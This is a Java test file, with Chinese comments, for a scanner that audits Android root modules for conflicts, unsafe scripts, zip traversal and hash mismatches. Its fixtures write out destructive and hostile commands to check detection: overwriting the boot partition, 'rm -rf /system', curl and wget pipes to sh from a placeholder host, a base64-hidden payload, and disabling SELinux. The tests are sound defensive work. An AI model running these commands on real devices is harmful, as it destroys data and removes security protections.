package com.dsh.perf.root;

import com.dsh.perf.root.ModuleSafety.AuditReport;
import com.dsh.perf.root.ModuleSafety.BootRecord;
import com.dsh.perf.root.ModuleSafety.Builder;
import com.dsh.perf.root.ModuleSafety.Environment;
import com.dsh.perf.root.ModuleSafety.Finding;
import com.dsh.perf.root.ModuleSafety.ModuleSnapshot;
import com.dsh.perf.root.ModuleSafety.RuntimeEvidence;
import com.dsh.perf.root.ModuleSafety.Severity;
import com.dsh.perf.root.ModuleSafety.Trigger;

import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileOutputStream;
import java.io.IOException;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Base64;
import java.util.Collections;
import java.util.List;
import java.util.Locale;
import java.util.zip.CRC32;

/**
 * 纯 JVM 测试（无 Android 依赖）。运行： sh test/module/run.sh
 */
public final class ModuleSafetyTest {
    private static int checks;

    public static void main(String[] args) throws Exception {
        testCompatibility();
        testProvidersAndEnvironment();
        testStatic();
        testTriggerGate();
        testZip();
        testDirectory();
        testRuntime();
        testShellDump();
        testDependenciesAndFolderConflict();
        testStrictHashAndInstallRelation();
        System.out.println("ModuleSafetyTest OK (" + checks + " checks)");
    }

    private static void testCompatibility() {
        Environment env = new Environment("KernelSU", "late-load", 36,
                Arrays.asList("arm64-v8a", "armeabi-v7a"));

        ModuleSnapshot a = mod("alpha").file("system/etc/a.conf").hash("system/etc/a.conf", "aa").build();
        ModuleSnapshot b = mod("beta").file("system/etc/a.conf").hash("system/etc/a.conf", "bb").build();
        List<Finding> f = ModuleSafety.compatibility(list(a, b), env);
        check(has(f, "OVERLAY_CONFLICT"), "different overlay content");
        check(!has(f, "OVERLAY_IDENTICAL"), "different hash should not be identical");

        ModuleSnapshot bSame = mod("beta").file("system/etc/a.conf").hash("system/etc/a.conf", "aa").build();
        f = ModuleSafety.compatibility(list(a, bSame), env);
        check(has(f, "OVERLAY_IDENTICAL"), "same overlay content");
        check(!has(f, "OVERLAY_CONFLICT"), "same hash must not conflict");

        ModuleSnapshot bSkip = mod("beta").file("skip_mount").file("system/etc/a.conf")
                .hash("system/etc/a.conf", "bb").build();
        f = ModuleSafety.compatibility(list(a, bSkip), env);
        check(!has(f, "OVERLAY_CONFLICT"), "skip_mount must disable overlay comparison");
        check(!has(f, "OVERLAY_IDENTICAL"), "skip_mount must disable overlay comparison");

        ModuleSnapshot svA = mod("one").file("system/vendor/etc/x").hash("system/vendor/etc/x", "1").build();
        ModuleSnapshot svB = mod("two").file("vendor/etc/x").hash("vendor/etc/x", "2").build();
        f = ModuleSafety.compatibility(list(svA, svB), env);
        check(has(f, "OVERLAY_CONFLICT"), "system/vendor and vendor normalization");

        ModuleSnapshot dup = mod("alpha").build();
        f = ModuleSafety.compatibility(list(a, dup), env);
        check(has(f, "DUPLICATE_MODULE_ID"), "duplicate id");
        check(find(f, "DUPLICATE_MODULE_ID").severity == ModuleSafety.Severity.HIGH, "duplicate id severity");

        ModuleSnapshot p1 = mod("p1").text("system.prop", "ro.demo.key=1\n").build();
        ModuleSnapshot p2 = mod("p2").text("system.prop", "ro.demo.key=2\n").build();
        f = ModuleSafety.compatibility(list(p1, p2), env);
        check(has(f, "SYSTEM_PROP_CONFLICT"), "system.prop conflict");

        ModuleSnapshot i1 = mod("i1").text("initrc/a.rc", "service demo-daemon /system/bin/demo\n").build();
        ModuleSnapshot i2 = mod("i2").text("initrc/b.rc", "service demo-daemon /system/bin/demo\n").build();
        f = ModuleSafety.compatibility(list(i1, i2), env);
        check(has(f, "INITRC_SERVICE_DUPLICATE"), "initrc service duplicate");

        ModuleSnapshot dangerous = mod("danger-script").text("service.sh", "setenforce 0\n").build();
        f = ModuleSafety.compatibility(list(dangerous), env);
        check(!has(f, "SHELL_SELINUX_DISABLE"), "compatibility must not scan scripts");

        // 重复 ID 必须在模块被禁用时消失
        ModuleSnapshot disabled = new Builder("beta")
                .moduleProp(prop("beta")).enabled(false).build();
        f = ModuleSafety.compatibility(list(mod("unique").build(), disabled), env);
        check(!has(f, "DUPLICATE_MODULE_ID"), "disabled module must not participate");
    }

    private static void testProvidersAndEnvironment() {
        Environment env = new Environment("KernelSU", "late-load", 36,
                Arrays.asList("arm64-v8a", "armeabi-v7a"));

        ModuleSnapshot zp1 = mod("zygisksu").file("bin/zygiskd64").build();
        ModuleSnapshot zp2 = mod("rezygisk").file("bin/zygisk-ptrace64").build();
        List<Finding> f = ModuleSafety.compatibility(list(zp1, zp2), env);
        check(has(f, "MULTIPLE_ZYGISK_PROVIDERS"), "multiple zygisk providers");

        ModuleSnapshot vec = mod("zygisk_vector").file("zygisk/arm64-v8a.so").build();
        ModuleSnapshot lsp = mod("zygisk_lsposed").file("zygisk/arm64-v8a.so").build();
        f = ModuleSafety.compatibility(list(vec, lsp), env);
        check(has(f, "MULTIPLE_XPOSED_FRAMEWORKS"), "multiple xposed frameworks");
        check(has(f, "ZYGISK_PROVIDER_MISSING"), "xposed needs zygisk provider");

        f = ModuleSafety.compatibility(list(vec, zp1), env);
        check(!has(f, "ZYGISK_PROVIDER_MISSING"), "provider present");

        ModuleSnapshot m1 = mod("meta1").putProp("metamodule", "true").build();
        ModuleSnapshot m2 = mod("meta2").putProp("metamodule", "1").build();
        f = ModuleSafety.compatibility(list(m1, m2), env);
        check(has(f, "MULTIPLE_METAMODULES"), "multiple metamodules");

        ModuleSnapshot sys = mod("sysmod").file("system/etc/sys.conf").build();
        f = ModuleSafety.compatibility(list(sys), env);
        check(has(f, "KSU_METAMODULE_MISSING"), "system overlay needs metamodule");

        ModuleSnapshot phases = mod("phases").file("preinit/preinit.conf").file("initrc/foo.rc")
                .file("post-fs-data.sh").build();
        f = ModuleSafety.compatibility(list(phases), env);
        check(has(f, "LATE_LOAD_PREINIT_SKIPPED"), "late-load preinit");
        check(has(f, "LATE_LOAD_INITRC_SKIPPED"), "late-load initrc");
        check(has(f, "LATE_LOAD_POST_FSDATA_SKIPPED"), "late-load post-fs-data");

        ModuleSnapshot y = mod("yamlmod").text("module.yaml",
                "schemaVersion: 1\nid: yamlmod\ncompatibility:\n  androidMinApi: 37\n  androidMaxApi: 40\n"
                        + "  architectures: [x86_64]\n").build();
        f = ModuleSafety.compatibility(list(y), env);
        check(has(f, "DECLARED_API_INCOMPATIBLE"), "yaml min api");
        check(has(f, "DECLARED_ABI_INCOMPATIBLE"), "yaml abi");

        ModuleSnapshot nativeAbi = mod("native-abi").file("lib/x86/libdemo.so").build();
        f = ModuleSafety.compatibility(list(nativeAbi), env);
        check(has(f, "NATIVE_ABI_INCOMPATIBLE"), "native abi");

        ModuleSnapshot idMismatch = new Builder("folder")
                .moduleProp("id=other\nname=x\nversion=1\nversionCode=1\nauthor=a\ndescription=d\n").build();
        f = ModuleSafety.compatibility(list(idMismatch), env);
        check(has(f, "MODULE_ID_MISMATCH"), "id/folder mismatch");

        ModuleSnapshot idBad = new Builder("bad").moduleProp("id=1bad\nname=x\nversion=1\n"
                + "versionCode=abc\nauthor=a\ndescription=d\n").build();
        f = ModuleSafety.compatibility(list(idBad), env);
        check(has(f, "MODULE_ID_INVALID"), "bad id");
        check(has(f, "MODULE_VERSION_INVALID"), "bad versionCode");

        ModuleSnapshot zipLike = new Builder("downloaded.zip")
                .moduleProp("id=fancy\nversionCode=1\n").fromZip(true).build();
        f = ModuleSafety.compatibility(list(zipLike), env);
        check(!has(f, "MODULE_ID_MISMATCH"), "zip filename is not expected to equal id");

        ModuleSnapshot noId = new Builder("noid").moduleProp("name=x\nversionCode=1\n").build();
        f = ModuleSafety.compatibility(list(noId), env);
        check(has(f, "MODULE_ID_MISSING"), "missing id");
    }

    private static void testStatic() {
        ModuleSafety.Severity hi = ModuleSafety.Severity.HIGH;

        ModuleSnapshot commented = mod("commented")
                .text("service.sh", "# dd if=/dev/zero of=/dev/block/by-name/boot\n# rm -rf /\n").build();
        List<Finding> f = ModuleSafety.staticAudit(ModuleSafety.Trigger.MODULE_RUN, commented);
        check(!has(f, "SHELL_BLOCK_WRITE"), "comments must be ignored");
        check(!has(f, "SHELL_RM_RF"), "comments must be ignored (rm)");

        ModuleSnapshot dd = mod("dd").text("service.sh",
                "dd if=/dev/zero of=/dev/block/by-name/boot bs=4096\n").build();
        f = ModuleSafety.staticAudit(ModuleSafety.Trigger.MODULE_RUN, dd);
        check(has(f, "SHELL_BLOCK_WRITE"), "dd block write");
        check(find(f, "SHELL_BLOCK_WRITE").severity == ModuleSafety.Severity.CRITICAL, "dd block severity");

        ModuleSnapshot rm = mod("rm").text("service.sh", "rm -rf /system\nrm -rf \"$MODPATH/tmp\"\n").build();
        f = ModuleSafety.staticAudit(ModuleSafety.Trigger.MODULE_RUN, rm);
        check(has(f, "SHELL_RM_RF"), "rm -rf /system");
        int rmCount = 0;
        for (Finding x : f) if (x.code.equals("SHELL_RM_RF")) rmCount++;
        check(rmCount == 1, "rm -rf own module dir must not be flagged: " + rmCount);

        ModuleSnapshot rmAdb = mod("rm-adb").text("uninstall.sh", "rm -rf -- /data/adb/example-residue\n").build();
        f = ModuleSafety.staticAudit(ModuleSafety.Trigger.MODULE_RUN, rmAdb);
        check(has(f, "SHELL_RM_ADB") && !has(f, "SHELL_RM_RF"), "specific /data/adb cleanup is review-only");

        ModuleSnapshot net = mod("net").text("service.sh", "curl -fsSL http://example.invalid/x.sh | sh\n").build();
        f = ModuleSafety.staticAudit(ModuleSafety.Trigger.MODULE_INSTALL, net);
        check(has(f, "SHELL_NETWORK_EXEC"), "network pipe to shell");
        check(find(f, "SHELL_NETWORK_EXEC").severity == ModuleSafety.Severity.CRITICAL, "net exec severity");

        String payload = "rm -rf /system; setenforce 0; dd if=/dev/zero of=/dev/block/by-name/boot";
        String b64 = Base64.getEncoder().encodeToString(payload.getBytes(StandardCharsets.UTF_8));
        ModuleSnapshot b64m = mod("b64").text("service.sh", "echo " + b64 + " | base64 -d | sh\n").build();
        f = ModuleSafety.staticAudit(ModuleSafety.Trigger.MODULE_RUN, b64m);
        check(has(f, "SHELL_DECODE_EXEC"), "base64 decode exec");
        check(has(f, "SHELL_ENCODED_PAYLOAD"), "base64 hidden payload decoded");

        ModuleSnapshot misc = mod("misc").text("service.sh",
                "setenforce 0\ninsmod /tmp/x.ko\necho 1 > /system/build.prop\n"
                        + "cp /data/local/tmp/x /system/bin/x\nchmod 777 /system/bin/x\n")
                .file("x.ko").file("preinit/preinit.conf").file("initrc/a.rc")
                .text("system.prop", "ro.secure=0\nnowhere\n").build();
        f = ModuleSafety.staticAudit(ModuleSafety.Trigger.MODULE_RUN, misc);
        check(has(f, "SHELL_SELINUX_DISABLE"), "setenforce");
        check(has(f, "SHELL_KERNEL_MODULE"), "insmod");
        check(has(f, "SHELL_PROTECTED_WRITE"), "protected write");
        check(has(f, "SHELL_PERMISSION_LOOSE"), "chmod loose");
        check(has(f, "KERNEL_MODULE_FILE"), "ko file");
        check(has(f, "PREINIT_PRESENT"), "preinit");
        check(has(f, "INITRC_PRESENT"), "initrc");
        check(has(f, "SYSTEM_PROP_SENSITIVE"), "sensitive system.prop");

        ModuleSnapshot props = mod("props")
                .moduleProp("id=props\nname=x\nversion=1\nversionCode=1\nauthor=a\ndescription=d\n"
                        + "updateJson=http://example.invalid/update.json\nactionIcon=../outside.png\n")
                .build();
        f = ModuleSafety.staticAudit(ModuleSafety.Trigger.MODULE_INSTALL, props);
        check(has(f, "PROP_UPDATE_JSON_INSECURE"), "http updateJson");
        check(has(f, "PROP_ICON_PATH"), "icon path traversal");

        ModuleSnapshot noProp = new Builder("noprop").build();
        f = ModuleSafety.staticAudit(ModuleSafety.Trigger.MODULE_RUN, noProp);
        check(has(f, "PROP_MISSING"), "missing module.prop");

        ModuleSnapshot removeMode = mod("remove-mode")
                .text("service.sh", "chmod -R go-rwx /data/adb/tools\n").build();
        f = ModuleSafety.staticAudit(ModuleSafety.Trigger.MODULE_RUN, removeMode);
        check(!has(f, "SHELL_PERMISSION_LOOSE"), "chmod -rwx is not world-writable");

        ModuleSnapshot signatures = mod("signatures").text("service.sh",
                "case \"$x\" in\n"
                        + "  *\"dd \"*\"of=/dev/block\"*) return 0 ;;\n"
                        + "  /boot|/boot/*) return 0 ;;\n"
                        + "esac\n"
                        + "if grep -qiE 'rm -rf /|mkfs|dd if=/dev/zero' \"$f\"; then :; fi\n").build();
        f = ModuleSafety.staticAudit(ModuleSafety.Trigger.MODULE_RUN, signatures);
        check(!has(f, "SHELL_BLOCK_WRITE"), "case pattern should not be a dd command");
        check(!has(f, "SHELL_PARTITION_TOOL"), "grep signature should not be a command");
        check(!has(f, "SHELL_SENSITIVE_PATH"), "case pattern path should not be sensitive access");

        // 连续行写法与变量展开：至少不要漏掉直接管道
        ModuleSnapshot multiline = mod("multiline").text("service.sh",
                "wget -qO- https://example.invalid/a \\\n | sh\n").build();
        f = ModuleSafety.staticAudit(ModuleSafety.Trigger.MODULE_RUN, multiline);
        check(has(f, "SHELL_NETWORK_EXEC"), "backslash continuation");
        check(hi.ordinal() <= find(f, "SHELL_NETWORK_EXEC").severity.ordinal(), "severity ordering");
    }

    private static void testTriggerGate() {
        ModuleSnapshot m = mod("gate").text("service.sh", "setenforce 0\n").build();
        check(!has(ModuleSafety.compatibility(list(m), null), "SHELL_SELINUX_DISABLE"),
                "compatibility is compatibility-only");
        ModuleSafety.AuditReport r = ModuleSafety.audit(ModuleSafety.Trigger.TEMP_ROOT, list(m));
        check(has(r.findings, "SHELL_SELINUX_DISABLE"), "audit with trigger scans");
        check(r.count(ModuleSafety.Severity.HIGH) >= 1, "report counts severity");
        try {
            ModuleSafety.staticAudit(null, m);
            check(false, "null trigger must throw");
        } catch (IllegalArgumentException expected) {
            checks++;
        }
        try {
            ModuleSafety.auditZip(null, null);
            check(false, "null trigger must throw for zip");
        } catch (IllegalArgumentException expected) {
            checks++;
        } catch (IOException e) {
            check(false, "unexpected io exception: " + e);
        }
    }

    private static void testZip() throws Exception {
        File dir = tempDir("zip-test");
        File zip = new File(dir, "demo.zip");
        List<ZEntry> entries = new ArrayList<ZEntry>();
        entries.add(new ZEntry("module.prop", ("id=zipmod\nname=Zip Mod\nversion=1\nversionCode=1\n"
                + "author=a\ndescription=d\n").getBytes(StandardCharsets.UTF_8), 0));
        entries.add(new ZEntry("service.sh", "setenforce 0\n".getBytes(StandardCharsets.UTF_8), 0));
        entries.add(new ZEntry("../evil.txt", "x".getBytes(StandardCharsets.UTF_8), 0));
        writeRawZip(zip, entries);
        ModuleSafety.ModuleSnapshot snap = ModuleSafety.readZip(zip);
        check(snap.fromZip, "zip source");
        check(snap.hasFile("service.sh"), "zip file list");
        check(has(snap.structuralFindings, "ZIP_PATH_TRAVERSAL"), "zip traversal structural");
        ModuleSafety.AuditReport r = ModuleSafety.auditZip(zip, ModuleSafety.Trigger.MODULE_INSTALL);
        check(has(r.findings, "SHELL_SELINUX_DISABLE"), "zip static scan");
        check(has(r.findings, "ZIP_PATH_TRAVERSAL"), "auditZip includes structural findings");
        check(!has(r.findings, "MODULE_ID_MISMATCH"), "zip filename/id mismatch not applicable");

        // upgrade: 同 ID 旧版不参与比较，避免误报重复 ID / 覆盖冲突
        File zip2 = new File(dir, "alpha.zip");
        List<ZEntry> e2 = new ArrayList<ZEntry>();
        e2.add(new ZEntry("module.prop", ("id=alpha\nname=A\nversion=2\nversionCode=2\nauthor=a\n"
                + "description=d\n").getBytes(StandardCharsets.UTF_8), 0));
        e2.add(new ZEntry("system/etc/a.conf", "new".getBytes(StandardCharsets.UTF_8), 0));
        writeRawZip(zip2, e2);
        ModuleSafety.ModuleSnapshot old = mod("alpha").file("system/etc/a.conf")
                .hash("system/etc/a.conf", "oldhash").build();
        r = ModuleSafety.auditZip(zip2, ModuleSafety.Trigger.MODULE_INSTALL, list(old), null);
        check(!has(r.findings, "DUPLICATE_MODULE_ID"), "upgrade should exclude old same-id module");
        check(!has(r.findings, "OVERLAY_CONFLICT"), "upgrade should not conflict with old same-id module");

        // 符号链接和 setuid 条目（中央目录 external attributes）
        File zip3 = new File(dir, "special.zip");
        List<ZEntry> e3 = new ArrayList<ZEntry>();
        e3.add(new ZEntry("module.prop", prop("special").getBytes(StandardCharsets.UTF_8), 0));
        e3.add(new ZEntry("link", "target.txt".getBytes(StandardCharsets.UTF_8), 0xA1FF << 16));
        e3.add(new ZEntry("setuid", "x".getBytes(StandardCharsets.UTF_8), 0x89ED << 16));
        writeRawZip(zip3, e3);
        snap = ModuleSafety.readZip(zip3);
        check(has(snap.structuralFindings, "ZIP_SYMLINK"), "zip symlink");
        check(has(snap.structuralFindings, "ZIP_SPECIAL_MODE"), "zip setuid");

        // 同名重复条目
        File zip4 = new File(dir, "dup.zip");
        List<ZEntry> e4 = new ArrayList<ZEntry>();
        e4.add(new ZEntry("module.prop", prop("dup").getBytes(StandardCharsets.UTF_8), 0));
        e4.add(new ZEntry("service.sh", "echo 1\n".getBytes(StandardCharsets.UTF_8), 0));
        e4.add(new ZEntry("service.sh", "echo 2\n".getBytes(StandardCharsets.UTF_8), 0));
        writeRawZip(zip4, e4);
        snap = ModuleSafety.readZip(zip4);
        check(has(snap.structuralFindings, "ZIP_DUPLICATE_ENTRY"), "zip duplicate entry");
        deleteTree(dir);
    }

    private static void testDirectory() throws Exception {
        File dir = tempDir("dir-test");
        File module = new File(dir, "dirmod");
        check(module.mkdirs(), "mkdir module");
        write(new File(module, "module.prop"), prop("dirmod"));
        write(new File(module, "service.sh"), "chmod 777 /system/bin/x\n");
        File sys = new File(module, "system/etc");
        check(sys.mkdirs(), "mkdir system");
        write(new File(sys, "x.conf"), "hello");
        try {
            Files.createSymbolicLink(new File(module, "escape").toPath(), new File("/etc/passwd").toPath());
        } catch (Exception ignored) {
            // 少数测试文件系统不支持符号链接，此时只跳过该断言。
        }
        ModuleSafety.ModuleSnapshot snap = ModuleSafety.readModuleDir(module, false);
        check("dirmod".equals(snap.label()), "dir label");
        check(snap.enabled, "dir enabled");
        check(snap.texts.containsKey("service.sh"), "dir reads shell");
        check(snap.hasFile("system/etc/x.conf"), "dir file list");
        check(snap.hashes.containsKey("system/etc/x.conf"), "dir overlay hash");
        if (new File(module, "escape").exists()) {
            check(snap.symlinks.contains("escape"), "symlink recorded");
            check(has(snap.structuralFindings, "READ_SYMLINK_ESCAPE"), "symlink escape");
        }
        ModuleSafety.AuditReport r = ModuleSafety.audit(ModuleSafety.Trigger.TEMP_ROOT, list(snap), null, null);
        check(has(r.findings, "SHELL_PERMISSION_LOOSE"), "audit scans directory scripts");
        deleteTree(dir);
    }

    private static void testRuntime() {
        Environment env = new Environment("KernelSU", "late-load", 36,
                Arrays.asList("arm64-v8a"));
        long t0 = 1000000L;
        List<ModuleSafety.BootRecord> hist = Arrays.asList(
                new ModuleSafety.BootRecord(t0, 100, 3000),
                new ModuleSafety.BootRecord(t0 + 60_000, 101, 20),
                new ModuleSafety.BootRecord(t0 + 120_000, 102, 25));
        List<String> logs = Arrays.asList(
                "E AndroidRuntime: FATAL EXCEPTION IN SYSTEM PROCESS: boom",
                "W Watchdog: killing system process due to blocked handler",
                "E AndroidRuntime: FATAL EXCEPTION: main",
                "avc: denied { read } for pid=1",
                "I normal line rk");
        ModuleSafety.RuntimeEvidence ev = new ModuleSafety.RuntimeEvidence(hist,
                Arrays.asList("zygiskd64 --workdir /data/x", "vectord"), Arrays.asList("zygiskd64", "vectord", "missingd"),
                logs, true);
        List<Finding> f = ModuleSafety.runtimeAudit(ModuleSafety.Trigger.TEMP_ROOT, ev, env);
        check(has(f, "RAPID_REBOOT_SUSPECTED"), "rapid reboot");
        check(has(f, "EXPECTED_PROCESS_NOT_FOUND"), "missing process");
        check(has(f, "SYSTEM_SERVER_CRASH_LOG"), "system server crash log");
        check(has(f, "WATCHDOG_KILL_LOG"), "watchdog log");
        check(has(f, "FATAL_EXCEPTION_LOG"), "fatal exception log");
        check(has(f, "SELINUX_DENIAL_LOG"), "selinux denial log");
        check(has(f, "LATE_LOAD_LIMITATIONS"), "late load limitation");
        check(!has(f, "PROCESS_LIST_UNAVAILABLE"), "processes were provided");

        ModuleSafety.RuntimeEvidence noRoot = new ModuleSafety.RuntimeEvidence(null,
                Collections.<String>emptyList(), Collections.<String>emptyList(), null, false);
        f = ModuleSafety.runtimeAudit(ModuleSafety.Trigger.TEMP_ROOT, noRoot, env);
        check(has(f, "ROOT_UNAVAILABLE"), "root unavailable");
        f = ModuleSafety.runtimeAudit(ModuleSafety.Trigger.MODULE_RUN,
                new ModuleSafety.RuntimeEvidence(null, null, Arrays.asList("demo"), null, true), env);
        check(has(f, "PROCESS_LIST_UNAVAILABLE"), "process list unavailable");
    }

    private static void testDependenciesAndFolderConflict() {
        ModuleSafety.Builder withDep = mod("needsdep").putProp("requires", "depmod, othermod@2.0");
        List<Finding> f = ModuleSafety.compatibility(list(withDep.build()), null);
        check(has(f, "MODULE_DEPENDENCY_MISSING"), "missing dependency");
        Finding missing = findEvidence(f, "MODULE_DEPENDENCY_MISSING", "depmod");
        check(missing != null, "missing dependency depmod reported");
        check(missing != null && missing.module.equals("needsdep"),
                "missing dependency should identify module");
        check(missing != null && missing.severity == ModuleSafety.Severity.MEDIUM,
                "missing dependency severity");
        check(missing != null && missing.message.contains("安装并启用"),
                "missing dependency plain reason");
        check(findEvidence(f, "MODULE_DEPENDENCY_MISSING", "othermod@2.0") != null,
                "dependency evidence keeps declared token: " + f);

        ModuleSafety.Builder both = mod("depmod");
        f = ModuleSafety.compatibility(list(withDep.build(), both.build()), null);
        check(has(f, "MODULE_DEPENDENCY_MISSING"), "othermod still missing");
        check(findEvidence(f, "MODULE_DEPENDENCY_MISSING", "othermod") != null,
                "only absent dependency reported");
        check(findEvidence(f, "MODULE_DEPENDENCY_MISSING", "depmod") == null,
                "present dependency not reported");
        check(!has(ModuleSafety.compatibility(list(mod("depmod").build(), mod("depmod").build()), null),
                "MODULE_DEPENDENCY_MISSING"), "present dependency not reported");

        f = ModuleSafety.compatibility(list(mod("selfdep").putProp("depends", "selfdep").build()), null);
        check(has(f, "MODULE_DEPENDENCY_SELF"), "self dependency");
        check(find(f, "MODULE_DEPENDENCY_SELF").severity == ModuleSafety.Severity.MEDIUM,
                "self dependency severity");

        // 同名目录、不同 ID 的冲突
        ModuleSafety.ModuleSnapshot a = new ModuleSafety.Builder("samefolder")
                .moduleProp(prop("id_a")).enabled(true).build();
        ModuleSafety.ModuleSnapshot b = new ModuleSafety.Builder("samefolder")
                .moduleProp(prop("id_b")).enabled(true).build();
        f = ModuleSafety.compatibility(list(a, b), null);
        check(has(f, "MODULE_FOLDER_CONFLICT"), "same folder conflict");
        check(find(f, "MODULE_FOLDER_CONFLICT").severity == ModuleSafety.Severity.HIGH,
                "folder conflict severity");
    }

    private static void testStrictHashAndInstallRelation() throws Exception {
        File dir = tempDir("strict-hash-test");
        File zip = new File(dir, "hashmod.zip");
        List<ZEntry> entries = new ArrayList<ZEntry>();
        entries.add(new ZEntry("module.prop", prop("hashmod").getBytes(StandardCharsets.UTF_8), 0));
        entries.add(new ZEntry("service.sh", "echo ok\n".getBytes(StandardCharsets.UTF_8), 0));
        writeRawZip(zip, entries);
        String hash = ModuleSafety.sha256File(zip);
        check(ModuleSafety.isSha256Hex(hash), "computed sha256 is valid hex");

        ModuleSafety.AuditReport ok = ModuleSafety.auditZipStrict(zip,
                ModuleSafety.Trigger.MODULE_INSTALL, null, null, hash.toUpperCase(Locale.ROOT));
        check(ok.hashVerified, "strict audit accepts matching expected hash");
        check(!has(ok.findings, "ZIP_SHA256_MISMATCH"), "no mismatch on matching hash");
        check(!has(ok.findings, "ZIP_SHA256_REQUIRED"), "expected hash supplied");
        check(!has(ok.findings, "ZIP_SHA256_INVALID"), "hash format valid");

        ModuleSafety.AuditReport bad = ModuleSafety.auditZipStrict(zip,
                ModuleSafety.Trigger.MODULE_INSTALL, null, null, "0".repeat(64));
        check(!bad.hashVerified, "mismatching hash must not verify");
        check(has(bad.findings, "ZIP_SHA256_MISMATCH"), "mismatching hash finding");
        check(find(bad.findings, "ZIP_SHA256_MISMATCH").severity
                == ModuleSafety.Severity.CRITICAL, "hash mismatch severity");

        ModuleSafety.AuditReport missing = ModuleSafety.auditZipStrict(zip,
                ModuleSafety.Trigger.MODULE_INSTALL, null, null, "  ");
        check(!missing.hashVerified && has(missing.findings, "ZIP_SHA256_REQUIRED"),
                "empty expected hash is required finding");
        ModuleSafety.AuditReport invalid = ModuleSafety.auditZipStrict(zip,
                ModuleSafety.Trigger.MODULE_INSTALL, null, null, "xyz");
        check(!invalid.hashVerified && has(invalid.findings, "ZIP_SHA256_INVALID"),
                "malformed expected hash rejected");

        // 同 ID 同版本 = 重复安装；更高版本 = 更新；更低版本 = 降级。
        ModuleSafety.ModuleSnapshot old = mod("hashmod").build();
        ModuleSafety.AuditReport same = ModuleSafety.auditZip(zip,
                ModuleSafety.Trigger.MODULE_INSTALL, list(old), null);
        check(has(same.findings, "MODULE_REINSTALL_SAME_VERSION"), "same version reinstall detected");
        check(find(same.findings, "MODULE_REINSTALL_SAME_VERSION").message.contains("覆盖"),
                "reinstall has plain reason");

        File zip2 = new File(dir, "hashmod2.zip");
        List<ZEntry> e2 = new ArrayList<ZEntry>();
        e2.add(new ZEntry("module.prop", prop("hashmod").replace("versionCode=1", "versionCode=2")
                .getBytes(StandardCharsets.UTF_8), 0));
        writeRawZip(zip2, e2);
        ModuleSafety.AuditReport up = ModuleSafety.auditZip(zip2,
                ModuleSafety.Trigger.MODULE_INSTALL, list(old), null);
        check(has(up.findings, "MODULE_UPGRADE_EXISTING"), "upgrade relation");
        check(!has(up.findings, "MODULE_REINSTALL_SAME_VERSION"), "upgrade not reinstall");

        File zip3 = new File(dir, "hashmod0.zip");
        List<ZEntry> e3 = new ArrayList<ZEntry>();
        e3.add(new ZEntry("module.prop", prop("hashmod").replace("versionCode=1", "versionCode=1")
                .getBytes(StandardCharsets.UTF_8), 0));
        writeRawZip(zip3, e3);
        ModuleSafety.ModuleSnapshot installed2 = new ModuleSafety.Builder("hashmod")
                .moduleProp(prop("hashmod").replace("versionCode=1", "versionCode=5")).enabled(true).build();
        ModuleSafety.AuditReport down = ModuleSafety.auditZip(zip3,
                ModuleSafety.Trigger.MODULE_INSTALL, list(installed2), null);
        check(has(down.findings, "MODULE_DOWNGRADE"), "downgrade relation");
        deleteTree(dir);
    }

    private static Finding findEvidence(List<Finding> findings, String code, String evidencePart) {
        for (Finding f : findings) {
            if (f.code.equals(code) && f.evidence.contains(evidencePart)) return f;
        }
        return null;
    }

    private static void testShellDump() {
        String prop = "id=dumpmod\nname=Dump\nversion=1\nversionCode=7\nauthor=a\ndescription=d\n";
        String sp = "ro.secure=0\n";
        String hash = "0000000000000000000000000000000000000000000000000000000000000001";
        String dump = "DSHMS1\n"
                + "M " + b64(prop) + "\n"
                + "F " + b64("module.prop") + "\n"
                + "F " + b64("system.prop") + "\n"
                + "H " + b64("system.prop") + " " + hash + "\n"
                + "L " + b64("escape") + " " + b64("/system/bin/evil") + "\n"
                + "T " + b64("system.prop") + " " + sp.length() + " " + b64(sp) + "\n"
                + "DONE\n";
        ModuleSnapshot s = ModuleSafety.readShellDump(dump, "dumpmod", false);
        check("dumpmod".equals(s.label()), "shell dump label");
        check(s.hasFile("system.prop") && hash.equals(s.hashes.get("system.prop")), "shell dump hash");
        check(sp.equals(s.texts.get("system.prop")), "shell dump text");
        check(s.symlinks.contains("escape"), "shell dump symlink");
        check(has(s.structuralFindings, "READ_SYMLINK_ESCAPE"), "shell dump escaped symlink");
        check(!s.hasCollectionProblem(), "complete dump is not a collection problem");
        List<Finding> f = ModuleSafety.staticAudit(ModuleSafety.Trigger.MODULE_RUN, s);
        check(has(f, "SYSTEM_PROP_SENSITIVE"), "shell dump static scan");

        ModuleSnapshot cut = ModuleSafety.readShellDump("DSHMS1\nF " + b64("module.prop") + "\n", "cut", false);
        check(has(cut.structuralFindings, "SHELL_DUMP_TRUNCATED"), "truncated dump");
        check(cut.hasCollectionProblem(), "truncated dump collection problem");
        ModuleSnapshot bad = ModuleSafety.readShellDump("su: permission denied", "bad", false);
        check(has(bad.structuralFindings, "SHELL_DUMP_INVALID"), "invalid dump");
        check(bad.hasCollectionProblem(), "invalid dump collection problem");

        String meta = ModuleSafety.buildShellDumpCommand("demo", false, false);
        check(meta.contains("INCLUDE_SCRIPTS=0"), "metadata dump flag");
        check(meta.contains("find \"$MOD\" -type f") && meta.contains("sha256sum"), "dump uses read-only tools");
        check(!meta.contains("rm -") && !meta.contains("chmod") && !meta.contains("reboot"), "dump is read-only");
        String full = ModuleSafety.buildShellDumpCommand("demo", true, true);
        check(full.contains("INCLUDE_SCRIPTS=1") && full.contains("*/update-binary"), "full dump flag");
        check(full.contains("/data/adb/modules_update/demo"), "update path");
        try {
            ModuleSafety.buildShellDumpCommand("../etc", false, true);
            check(false, "unsafe folder must throw");
        } catch (IllegalArgumentException expected) {
            checks++;
        }
    }

    // ---------- 测试辅助 ----------

    private static ModuleSafety.Builder mod(String id) {
        return new ModuleSafety.Builder(id).moduleProp(prop(id)).enabled(true);
    }

    private static String prop(String id) {
        return "id=" + id + "\nname=" + id + "\nversion=1.0\nversionCode=1\nauthor=test\ndescription=test\n";
    }

    private static String b64(String text) {
        return Base64.getEncoder().encodeToString(text.getBytes(StandardCharsets.UTF_8));
    }

    private static List<ModuleSafety.ModuleSnapshot> list(ModuleSafety.ModuleSnapshot... ms) {
        return Arrays.asList(ms);
    }

    private static boolean has(List<Finding> findings, String code) {
        return find(findings, code) != null;
    }

    private static Finding find(List<Finding> findings, String code) {
        for (Finding f : findings) if (f.code.equals(code)) return f;
        return null;
